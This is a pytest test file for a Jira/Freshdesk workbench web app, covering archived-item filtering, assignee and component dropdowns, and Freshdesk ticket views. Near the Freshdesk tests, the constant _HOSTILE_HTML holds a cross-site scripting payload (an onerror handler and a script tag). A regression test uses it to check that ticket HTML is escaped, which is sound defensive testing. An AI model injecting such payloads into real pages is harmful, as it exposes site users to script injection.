                "fixVersions": [{"name": "sat-archived"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "sat-unreleased", "released": False, "archived": False},
            {"id": "2", "name": "sat-released", "released": True, "archived": False},
            {"id": "3", "name": "sat-archived", "released": False, "archived": True},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _fix_version_checklist(client.get("/", params={"project": "SAT", "show_released": "1"}).text)

    assert "sat-unreleased" in checklist
    assert "sat-released" in checklist
    assert "sat-archived" not in checklist


def test_items_page_hides_archived_items_by_default(tmp_path: Path) -> None:
    # An item counts as archived, for now, if any of its own fix versions
    # is itself an archived version (see is_archived_item) -- hidden by
    # default, same as Done/Closed items are under "Active only".
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "current item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-unreleased"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "archived item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-archived"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(
        tmp_path,
        "SAT",
        [
            {"id": "1", "name": "sat-unreleased", "released": False, "archived": False},
            {"id": "2", "name": "sat-archived", "released": False, "archived": True},
        ],
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    hidden = client.get("/", params={"project": "SAT"})
    assert "SAT-1" in hidden.text
    assert "SAT-2" not in hidden.text

    revealed = client.get("/", params={"project": "SAT", "show_archived": "1"})
    assert "SAT-1" in revealed.text
    assert "SAT-2" in revealed.text


def test_items_page_show_archived_checkbox_reflects_query_state(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    unchecked = client.get("/").text
    checked = client.get("/", params={"show_archived": "1"}).text

    assert 'name="show_archived" value="1" ' in unchecked and 'name="show_archived" value="1" checked' not in unchecked
    assert 'name="show_archived" value="1" checked' in checked


def test_items_page_hides_items_with_an_archived_component_by_default(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "current",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "helm-chart"}],
            },
        },
    )
    write_json(
        tmp_path / "components/compB/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "archived component item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "components": [{"name": "terraform"}],
            },
        },
    )
    build_manifest(tmp_path)
    set_component_archived(tmp_path, "SAT", "terraform", True)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    hidden = client.get("/", params={"project": "SAT"})
    assert "SAT-1" in hidden.text
    assert "SAT-2" not in hidden.text

    revealed = client.get("/", params={"project": "SAT", "show_archived": "1"})
    assert "SAT-1" in revealed.text
    assert "SAT-2" in revealed.text


def test_items_page_component_dropdown_excludes_archived_but_keeps_it_as_the_current_pill(tmp_path: Path) -> None:
    _write_sat_issue_with_component(tmp_path, "SAT-1", "helm-chart")
    _write_sat_issue_with_component(tmp_path, "SAT-2", "training")
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/customfield_10071-options.json",
        {
            "project": "SAT",
            "field": "customfield_10071",
            "options": [{"id": "1", "value": "helm-chart"}, {"id": "2", "value": "training"}],
        },
    )
    set_component_archived(tmp_path, "SAT", "training", True)
    client = TestClient(create_app(tmp_path, _custom_field_options_config()))

    # SAT-2's own component is now archived, so it needs show_archived=1
    # just to appear on the page at all (see the filtering test above).
    response = client.get("/", params={"show_archived": "1"})

    row_start = response.text.index(">SAT-2<")
    row_end = response.text.index("</tr>", row_start)
    row = response.text[row_start:row_end]
    assert "training" in row  # still shown as SAT-2's own current value

    widget_start = response.text.index('name="field" value="customfield_10071"')
    widget = response.text[widget_start : widget_start + 1000]
    options_html = _icon_select_template_content(response.text, widget)
    assert "training" not in options_html  # but not offered as a fresh pick anymore
    assert "helm-chart" in options_html


def test_meta_components_page_shows_archived_tag_and_toggle_action(tmp_path: Path) -> None:
    write_json(
        tmp_path / "manifest.json",
        {
            "workItems": [
                {"key": "SAT-1", "project": "SAT", "component": "helm-chart", "status": "To Do"},
                {"key": "SAT-2", "project": "SAT", "component": "terraform", "status": "To Do"},
            ],
        },
    )
    set_component_archived(tmp_path, "SAT", "helm-chart", True)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/components", params={"project": "SAT"})

    assert response.status_code == 200
    # Archived components stay listed on this admin page (unlike the Items
    # list and the assignment dropdowns) -- just tagged, with a toggle.
    archived_start = response.text.index("helm-chart")
    archived_row_end = response.text.index("</tr>", archived_start)
    archived_row = response.text[archived_start:archived_row_end]
    assert "Archived" in archived_row
    assert ">Unarchive<" in archived_row
    assert 'name="archived" value="0"' in archived_row

    active_start = response.text.index("terraform")
    active_row_end = response.text.index("</tr>", active_start)
    active_row = response.text[active_start:active_row_end]
    assert ">Archive<" in active_row
    assert 'name="archived" value="1"' in active_row


def test_post_meta_component_archive_toggles_local_state_without_a_jira_call(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/components/archive",
        data={"project": "SAT", "name": "helm-chart", "archived": "1"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash_kind=success" in response.headers["location"]
    assert load_component_settings(tmp_path) == {"archivedComponents": {"SAT": ["helm-chart"]}}
    # Purely local -- Jira has no archived concept for components at all.
    assert fake.calls == []

    client.post(
        "/meta/components/archive",
        data={"project": "SAT", "name": "helm-chart", "archived": "0"},
        follow_redirects=False,
    )

    assert load_component_settings(tmp_path) == {"archivedComponents": {}}


def test_items_page_show_released_toggle_submits_on_change(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'name="show_released" value="1"  onchange="this.form.submit()"' in response.text


def test_items_page_currently_selected_version_stays_visible_even_if_hidden_by_default(tmp_path: Path) -> None:
    # Toggling "show released" off must never silently un-submit a
    # released version you'd already picked -- it should stay checked and
    # visible until you explicitly uncheck/clear it.
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "released item",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "fixVersions": [{"name": "sat-released"}],
            },
        },
    )
    build_manifest(tmp_path)
    _write_versions_cache(tmp_path, "SAT", [{"id": "1", "name": "sat-released", "released": True, "archived": False}])
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    checklist = _fix_version_checklist(
        client.get("/", params={"project": "SAT", "fixVersion": "sat-released"}).text
    )

    assert 'value="sat-released" checked' in checklist


def _fix_version_details_tag(response_text: str) -> str:
    """The Fix version field's own opening <details ...> tag, e.g.
    '<details class="filter-field">' or '...filter-field" open>'."""
    start = response_text.rindex("<details", 0, response_text.index("<summary>Fix version"))
    return response_text[start : response_text.index(">", start) + 1]


def test_items_page_fix_version_panel_stays_open_when_show_released_is_on(tmp_path: Path) -> None:
    # Regression: clicking "show released" resubmits the whole form (a real
    # page reload, no JS state survives that) -- without force_open, the
    # freshly-rendered <details> has no open attribute and snaps shut on
    # the very reload the click just triggered, even though the checkbox
    # itself did toggle correctly.
    client = _synced_client(tmp_path)

    closed_tag = _fix_version_details_tag(client.get("/", params={"show_released": "0"}).text)
    open_tag = _fix_version_details_tag(client.get("/", params={"show_released": "1"}).text)

    assert " open" not in closed_tag
    assert " open" in open_tag


def test_items_page_filter_panels_stay_closed_even_with_a_selection(tmp_path: Path) -> None:
    # Having a value already selected used to auto-open every matching
    # filter's panel on every page load -- annoying once several filters
    # are set, since they'd all pop open at once. Only the badge count
    # should show; the panel itself stays collapsed until clicked, except
    # for the narrow force_open cases (see the show_released test above).
    client = _synced_client(tmp_path)

    response = client.get("/", params={"fixVersion": "helm-chart-sa 3.4.4"})

    assert " open" not in _fix_version_details_tag(response.text)
    assert '<span class="badge">1</span>' in response.text


def test_items_page_status_component_assignee_options_scoped_to_selected_project(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "SAT-only-status"},
                "components": [{"name": "SAT-only-component"}],
                "assignee": {"displayName": "SAT Only Assignee"},
            },
        },
    )
    write_json(
        tmp_path / "components/other/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "PLAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "PLAT-only-status"},
                "components": [{"name": "PLAT-only-component"}],
                "assignee": {"displayName": "PLAT Only Assignee"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    unscoped = client.get("/").text
    for field, sat_value, plat_value in (
        ("Status", "SAT-only-status", "PLAT-only-status"),
        ("Component", "SAT-only-component", "PLAT-only-component"),
        ("Assignee", "SAT Only Assignee", "PLAT Only Assignee"),
    ):
        checklist = _field_checklist(unscoped, field)
        assert sat_value in checklist
        assert plat_value in checklist

    scoped = client.get("/", params={"project": "SAT"}).text
    for field, sat_value, plat_value in (
        ("Status", "SAT-only-status", "PLAT-only-status"),
        ("Component", "SAT-only-component", "PLAT-only-component"),
        ("Assignee", "SAT Only Assignee", "PLAT Only Assignee"),
    ):
        checklist = _field_checklist(scoped, field)
        assert sat_value in checklist
        assert plat_value not in checklist


def test_items_page_status_component_assignee_options_scoped_to_selected_board(tmp_path: Path) -> None:
    # A selected board narrows these dropdowns the same way an explicit
    # Project checkbox does -- even with no Project checkbox ticked at
    # all, which is the normal state once you've picked a board (see
    # items_page's per-board "clean slate": switching to a never-before-
    # seen board resets the Project checkboxes to empty, and that empty
    # selection then gets remembered forever in the per-board cookie).
    # Regression: this used to fall back to every synced project's values
    # whenever Project itself was unset, regardless of which board was
    # selected.
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "SAT-only-status"},
                "components": [{"name": "SAT-only-component"}],
                "assignee": {"displayName": "SAT Only Assignee"},
            },
        },
    )
    write_json(
        tmp_path / "components/other/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "PLAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "PLAT-only-status"},
                "components": [{"name": "PLAT-only-component"}],
                "assignee": {"displayName": "PLAT Only Assignee"},
            },
        },
    )
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {
            "project": "SAT",
            "boards": [{"id": 1, "name": "SAT board", "predicate": {"op": "eq", "field": "project", "value": "SAT"}}],
        },
    )
    from jira_workbench.db import recompute_board_membership

    recompute_board_membership(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/", params={"board": "SAT board"})

    for field, sat_value, plat_value in (
        ("Status", "SAT-only-status", "PLAT-only-status"),
        ("Component", "SAT-only-component", "PLAT-only-component"),
        ("Assignee", "SAT Only Assignee", "PLAT Only Assignee"),
    ):
        checklist = _field_checklist(response.text, field)
        assert sat_value in checklist
        assert plat_value not in checklist


def test_items_page_board_scoped_options_include_freshdesk_items_on_a_mixed_local_board(tmp_path: Path) -> None:
    # A local board can hold Jira issues and Freshdesk tickets together;
    # with no Project checkbox ticked, the board's projects must be
    # gathered from every source, or the Freshdesk tickets' own values
    # (here the "Closed" status) vanish from the filter options.
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, status=5)})
    add_response = client.post(
        "/meta/boards/add",
        data={"project": "SAT", "name": "Mixed board", "board_project": "SAT,FRESHDESK"},
        follow_redirects=False,
    )
    assert add_response.status_code == 303

    response = client.get("/", params={"active": "0", "board": "Mixed board"})

    assert "FD-1" in response.text
    assert "SAT-1" in response.text
    assert 'value="Closed"' in _field_checklist(response.text, "Status")


def _write_two_assignee_issues(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/helm-chart/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {"summary": "One", "issuetype": {"name": "Task"}, "assignee": {"displayName": "Al Baker"}},
        },
    )
    write_json(
        tmp_path / "components/helm-chart/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {"summary": "Two", "issuetype": {"name": "Task"}, "assignee": {"displayName": "Serge Colle"}},
        },
    )
    build_manifest(tmp_path)


def test_items_page_assignee_filter_shows_ex_members_too(tmp_path: Path) -> None:
    # The FILTER checklist (narrowing the list to whoever an issue is
    # currently assigned to) must still be able to find issues assigned to
    # someone who's since left -- unlike the ASSIGN dropdown below, it
    # keeps using unrestricted local observation.
    _write_two_assignee_issues(tmp_path)
    write_json(tmp_path / "meta/SAT/assignees.json", {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}]})
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    checklist = _field_checklist(response.text, "Assignee")
    assert "Al Baker" in checklist
    assert "Serge Colle" in checklist


def test_items_page_assignee_edit_dropdown_only_offers_active_members(tmp_path: Path) -> None:
    # Al Baker is only in this project's synced ISSUE HISTORY, not in the
    # refreshed assignable-users cache (jira-wb meta refresh --assignees)
    # -- he shouldn't be offered as someone NEW work can be assigned to,
    # even though SAT-1 (still assigned to him) must keep showing him as
    # its own current value.
    _write_two_assignee_issues(tmp_path)
    write_json(tmp_path / "meta/SAT/assignees.json", {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}]})
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    row_start = response.text.index(">SAT-2<")
    row_end = response.text.index("</tr>", row_start)
    sat2_widget_start = response.text.index('name="field" value="assignee"', row_start, row_end)
    sat2_widget = response.text[sat2_widget_start : sat2_widget_start + 1500]
    assert "Serge Colle" in sat2_widget
    assert "Al Baker" not in sat2_widget

    sat1_row_start = response.text.index(">SAT-1<")
    sat1_widget_start = response.text.index('name="field" value="assignee"', sat1_row_start)
    sat1_widget = response.text[sat1_widget_start : sat1_widget_start + 1500]
    assert "Al Baker" in sat1_widget  # still shown as SAT-1's own current value


def test_items_page_shared_assignee_menu_template_excludes_ex_members(tmp_path: Path) -> None:
    # Every row's assignee menu is cloned lazily from one shared <template>
    # per project -- that template must hold the roster only, not every
    # name observed on synced issues (Al Baker is still SAT-1's assignee,
    # but no longer on the project's Access roster).
    _write_two_assignee_issues(tmp_path)
    write_json(tmp_path / "meta/SAT/assignees.json", {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}]})
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    templates = re.findall(r'<template id="tpl-[^"]*">.*?</template>', response.text, re.S)
    assignee_templates = [t for t in templates if "Serge Colle" in t]
    assert assignee_templates
    assert all("Al Baker" not in t for t in assignee_templates)


def test_items_page_assignee_edit_dropdown_falls_back_to_local_observation_without_a_refreshed_cache(
    tmp_path: Path,
) -> None:
    # jira-wb meta refresh --assignees has never been run for this project
    # -- no meta/SAT/assignees.json exists yet -- so the edit dropdown
    # falls back to the old local-observation behavior rather than
    # offering nobody at all.
    _write_two_assignee_issues(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/")

    row_start = response.text.index(">SAT-2<")
    widget_start = response.text.index('name="field" value="assignee"', row_start)
    widget = response.text[widget_start : widget_start + 1500]
    options_html = _icon_select_template_content(response.text, widget)
    assert "Al Baker" in options_html


def test_item_detail_page_assignee_dropdown_only_offers_active_members(tmp_path: Path) -> None:
    _write_two_assignee_issues(tmp_path)
    write_json(tmp_path / "meta/SAT/assignees.json", {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}]})
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-2")

    widget_start = response.text.index('name="field" value="assignee"')
    widget = response.text[widget_start : widget_start + 1500]
    assert "Serge Colle" in widget
    assert "Al Baker" not in widget


def _write_sat_issue_with_component(tmp_path: Path, key: str, component_value: str) -> None:
    write_json(
        tmp_path / f"components/{component_value}/{key}/issue.json",
        {
            "key": key,
            "fields": {
                "summary": key,
                "issuetype": {"name": "Task"},
                "customfield_10071": {"value": component_value},
            },
        },
    )


def _custom_field_options_config() -> WorkbenchConfig:
    return WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))


def test_items_page_component_edit_dropdown_includes_options_never_used_by_any_issue(tmp_path: Path) -> None:
    # Regression: the component EDIT dropdown used to be built purely from
    # local observation (_project_scoped_options), which can only ever
    # list values already used on a synced issue -- a value that's real in
    # Jira (confirmed via jira-wb meta refresh --components, or added
    # straight from Jira's own UI) but not yet assigned to anything was
    # invisible in the dropdown even though it correctly showed up on the
    # Meta > Components page, which reads the same refreshed cache
    # directly.
    _write_sat_issue_with_component(tmp_path, "SAT-1", "helm-chart")
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/customfield_10071-options.json",
        {
            "project": "SAT",
            "field": "customfield_10071",
            "options": [{"id": "1", "value": "helm-chart"}, {"id": "2", "value": "training"}],
        },
    )
    client = TestClient(create_app(tmp_path, _custom_field_options_config()))

    response = client.get("/")

    widget_start = response.text.index('name="field" value="customfield_10071"')
    widget = response.text[widget_start : widget_start + 1000]
    assert "helm-chart" in widget
    # "training" isn't the current value, so it only lives in the shared
    # <template> the widget's own menu is lazily populated from (see
    # _icon_select_template_content), not inline in the trigger's own pill.
    options_html = _icon_select_template_content(response.text, widget)
    assert "training" in options_html


def test_items_page_component_edit_dropdown_falls_back_to_local_observation_without_a_refreshed_cache(
    tmp_path: Path,
) -> None:
    _write_sat_issue_with_component(tmp_path, "SAT-1", "helm-chart")
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, _custom_field_options_config()))

    response = client.get("/")

    widget_start = response.text.index('name="field" value="customfield_10071"')
    widget = response.text[widget_start : widget_start + 1000]
    assert "helm-chart" in widget


def test_item_detail_page_component_edit_dropdown_includes_options_never_used_by_any_issue(tmp_path: Path) -> None:
    _write_sat_issue_with_component(tmp_path, "SAT-1", "helm-chart")
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/customfield_10071-options.json",
        {
            "project": "SAT",
            "field": "customfield_10071",
            "options": [{"id": "1", "value": "helm-chart"}, {"id": "2", "value": "training"}],
        },
    )
    client = TestClient(create_app(tmp_path, _custom_field_options_config()))

    response = client.get("/items/SAT-1")

    widget_start = response.text.index('name="field" value="customfield_10071"')
    widget = response.text[widget_start : widget_start + 1000]
    # "training" isn't the current value, so it only lives in the widget's
    # own inline <template> (see _detail_pill_field_html), not in the
    # trigger/pill markup that follows the "field" hidden input.
    options_html = _icon_select_template_content(response.text, widget)
    assert "training" in options_html


def test_new_issue_page_component_dropdown_includes_options_never_used_by_any_issue(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _write_sat_issue_with_component(tmp_path, "SAT-1", "helm-chart")
    build_manifest(tmp_path)
    write_json(
        tmp_path / "meta/SAT/customfield_10071-options.json",
        {
            "project": "SAT",
            "field": "customfield_10071",
            "options": [{"id": "1", "value": "helm-chart"}, {"id": "2", "value": "training"}],
        },
    )
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        jira_url="https://example.atlassian.net",
        jira_email="user@example.com",
        jira_api_token="token",
    )
    client = TestClient(create_app(tmp_path, config))
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "customfield_10071": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assert "training" in response.text


def test_items_page_assignee_edit_dropdown_respects_manual_exclude_list_with_a_cache(tmp_path: Path) -> None:
    # Confirmed in practice against a real Jira instance: someone can keep
    # holding the project's Administrator/Member role (and so keep
    # appearing in the refreshed cache) long after they've actually
    # stopped working on the project -- config.toml's exclude_assignees is
    # the manual override for exactly that gap.
    _write_two_assignee_issues(tmp_path)
    write_json(
        tmp_path / "meta/SAT/assignees.json",
        {"project": "SAT", "assignees": [{"displayName": "Serge Colle"}, {"displayName": "Matt Petrillo"}]},
    )
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", exclude_assignees=("Matt Petrillo",)),))
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    row_start = response.text.index(">SAT-2<")
    widget_start = response.text.index('name="field" value="assignee"', row_start)
    widget = response.text[widget_start : widget_start + 1500]
    assert "Serge Colle" in widget
    assert "Matt Petrillo" not in widget


def test_items_page_assignee_edit_dropdown_respects_manual_exclude_list_without_a_cache(tmp_path: Path) -> None:
    # The exclude list must also apply to the local-observation fallback,
    # not just the refreshed-cache path.
    _write_two_assignee_issues(tmp_path)
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", exclude_assignees=("Al Baker",)),))
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/")

    row_start = response.text.index(">SAT-2<")
    widget_start = response.text.index('name="field" value="assignee"', row_start)
    widget = response.text[widget_start : widget_start + 1500]
    assert "Serge Colle" in widget
    assert "Al Baker" not in widget


def test_items_page_shows_freshdesk_tickets_alongside_jira_items(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0"})

    assert "SAT-1" in response.text
    assert "FD-1" in response.text
    assert "FD-2" in response.text


def test_items_page_freshdesk_rows_have_no_bulk_select_checkbox(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0"})

    fd_row_start = response.text.index(">FD-1<")
    row_html = response.text[max(0, fd_row_start - 400) : fd_row_start]
    assert 'name="keys" value="FD-1"' not in row_html


def test_items_page_freshdesk_rows_are_not_editable_pill_selects(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0"})

    assert '/items/FD-1/fields' not in response.text
    assert '/items/FD-2/fields' not in response.text


def test_items_page_total_count_includes_freshdesk_tickets(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0"})

    assert "4 of 4 synced items match the current filter." in response.text


def test_items_page_project_filter_offers_freshdesk_as_a_project(tmp_path: Path) -> None:
    # Project/Status/Component/Assignee checkboxes render inside _filter_form,
    # in the page's header filter panel -- not <aside>, which is a separate
    # sidebar element (_board_scope_section's own Board/Scope/Swimlane
    # selectors only).
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0"})

    assert 'value="FRESHDESK"' in response.text
    assert 'value="SAT"' in response.text


def test_items_page_selecting_freshdesk_project_isolates_freshdesk_tickets(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/", params={"active": "0", "project": "FRESHDESK"})

    assert "FD-1" in response.text
    assert "FD-2" in response.text
    assert "SAT-1" not in response.text
    assert "SAT-2" not in response.text


def test_items_page_status_filter_reflects_freshdesk_statuses_when_scoped(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(
        tmp_path, tickets={1: _ticket(1, status=2), 2: _ticket(2, status=5)}
    )

    response = client.get("/", params={"active": "0", "project": "FRESHDESK"})

    assert 'value="Open"' in response.text
    assert 'value="Closed"' in response.text


def test_items_page_works_with_freshdesk_only_and_no_jira_manifest(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, sync_jira=False)

    response = client.get("/", params={"active": "0"})

    assert "No manifest found" not in response.text
    assert "FD-1" in response.text
    assert "FD-2" in response.text


def test_item_detail_page_renders_a_freshdesk_ticket(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(
        tmp_path, tickets={1: _ticket(1, subject="Login broken", tags=["vip"])}
    )

    response = client.get("/items/FD-1")

    assert response.status_code == 200
    assert "<h1>FD-1</h1>" in response.text
    assert "Login broken" in response.text
    assert "Alice Agent" in response.text
    assert "Support" in response.text
    assert "read-only in this workbench" in response.text


def test_item_detail_page_freshdesk_ticket_shows_its_requester(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(
        tmp_path,
        tickets={1: _ticket(1, requester={"name": "Jane Customer", "email": "jane@example.com"})},
    )

    response = client.get("/items/FD-1")

    assert "Jane Customer" in response.text
    assert "jane@example.com" in response.text


def test_item_detail_page_freshdesk_ticket_shows_its_conversation(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1)})

    response = client.get("/items/FD-1")

    assert "reply on 1" in response.text


_HOSTILE_HTML = '<img src=x onerror="alert(1)"><script>alert(2)</script><p>Hello <b>agent</b></p>'


def test_item_detail_page_freshdesk_html_is_rendered_as_escaped_text(tmp_path: Path) -> None:
    # Regression (#52 review): ticket descriptions and conversation bodies are
    # written by external requesters; raw HTML here was a stored-XSS path on
    # the same origin as the Jira-writing routes.
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, description=_HOSTILE_HTML)})
    write_json(tmp_path / "freshdesk/tickets/1/conversations.json", [{"body": _HOSTILE_HTML}])

    response = client.get("/items/FD-1")

    assert response.status_code == 200
    assert "onerror" not in response.text
    assert "<script>alert" not in response.text
    assert "alert(2)" not in response.text  # script content dropped, not shown as text
    assert response.text.count("Hello agent") == 2  # description + conversation, as text


def test_item_detail_page_freshdesk_prefers_and_escapes_the_plain_text_field(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(
        tmp_path, tickets={1: _ticket(1, description=_HOSTILE_HTML, description_text="Plain <b>text</b>")}
    )

    response = client.get("/items/FD-1")

    assert "Plain &lt;b&gt;text&lt;/b&gt;" in response.text
    assert "onerror" not in response.text


def test_api_item_returns_a_freshdesk_ticket_listed_by_api_items(tmp_path: Path) -> None:
    # /api/items lists FD-<id> entries, so /api/items/FD-<id> must resolve them as the HTML page does.
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, subject="Login broken")})

    response = client.get("/api/items/FD-1")

    assert response.status_code == 200
    assert response.json()["ticket"]["subject"] == "Login broken"
    assert "conversations" in response.json()


def test_api_item_404s_for_a_key_that_matches_neither_source(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    assert client.get("/api/items/FD-999").status_code == 404


def test_item_detail_page_404s_for_a_key_that_matches_neither_source(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path)

    response = client.get("/items/FD-999")

    assert response.status_code == 404


def test_item_detail_page_freshdesk_ticket_links_to_a_known_jira_project_tag(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, tags=["escalated_to_eng", "SAT-1"])})

    response = client.get("/items/FD-1")

    assert "Linked Jira issues" in response.text
    assert '<a href="/items/SAT-1">SAT-1</a>' in response.text


def test_item_detail_page_freshdesk_ticket_omits_linked_section_with_no_match(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, tags=[])})

    response = client.get("/items/FD-1")

    assert "Linked Jira issues" not in response.text


def test_item_detail_page_freshdesk_ticket_ignores_a_tag_from_an_unsynced_project(tmp_path: Path) -> None:
    # STA isn't a configured/synced Jira project in this fixture -- same
    # real-world shape as this account's own Craft.io idea ids.
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1, tags=["STA-1036"])})

    response = client.get("/items/FD-1")

    assert "Linked Jira issues" not in response.text


def test_item_detail_page_jira_issue_links_to_a_freshdesk_ticket_via_comment_mirror(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1)})
    (comments_path,) = tmp_path.glob("components/*/SAT-1/comments.json")
    write_json(
        comments_path,
        {"comments": [{"body": "Ticket ID: 1 Note Added by Steve Place in Freshdesk: following up", "author": {}}]},
    )

    response = client.get("/items/SAT-1")

    assert "Linked Freshdesk tickets" in response.text
    assert '<a href="/items/FD-1">FD-1</a>' in response.text


def test_item_detail_page_jira_issue_does_not_link_to_an_unsynced_freshdesk_ticket(tmp_path: Path) -> None:
    client = _synced_client_with_freshdesk(tmp_path, tickets={1: _ticket(1)})
    (comments_path,) = tmp_path.glob("components/*/SAT-1/comments.json")
    write_json(
        comments_path,
        {"comments": [{"body": "Ticket ID: 999 Note Added by Steve Place in Freshdesk: following up", "author": {}}]},
    )

    response = client.get("/items/SAT-1")

    assert "Linked Freshdesk tickets" not in response.text


def test_assistant_page_renders_a_blank_form(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/assistant")

    assert response.status_code == 200
    assert '<select name="engine">' in response.text
    assert '<option value="claude"' in response.text
    assert '<option value="codex"' in response.text
    assert "<textarea" in response.text
    assert 'name="conversation"' not in response.text


def test_assistant_page_unknown_conversation_falls_back_to_a_blank_form(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/assistant", params={"conversation": "does-not-exist"})

    assert response.status_code == 200
    assert 'name="conversation"' not in response.text


class _SyncThread:
    """Stands in for threading.Thread -- runs `target` synchronously on
    .start() instead of spawning a real background thread, so a test can
    assert on the outcome of post_assistant's background work
    deterministically instead of racing a real one."""

    def __init__(self, target, daemon=True) -> None:
        self._target = target

    def start(self) -> None:
        self._target()


def _conversation_id_from_location(location: str) -> str:
    return location.split("conversation=")[1]


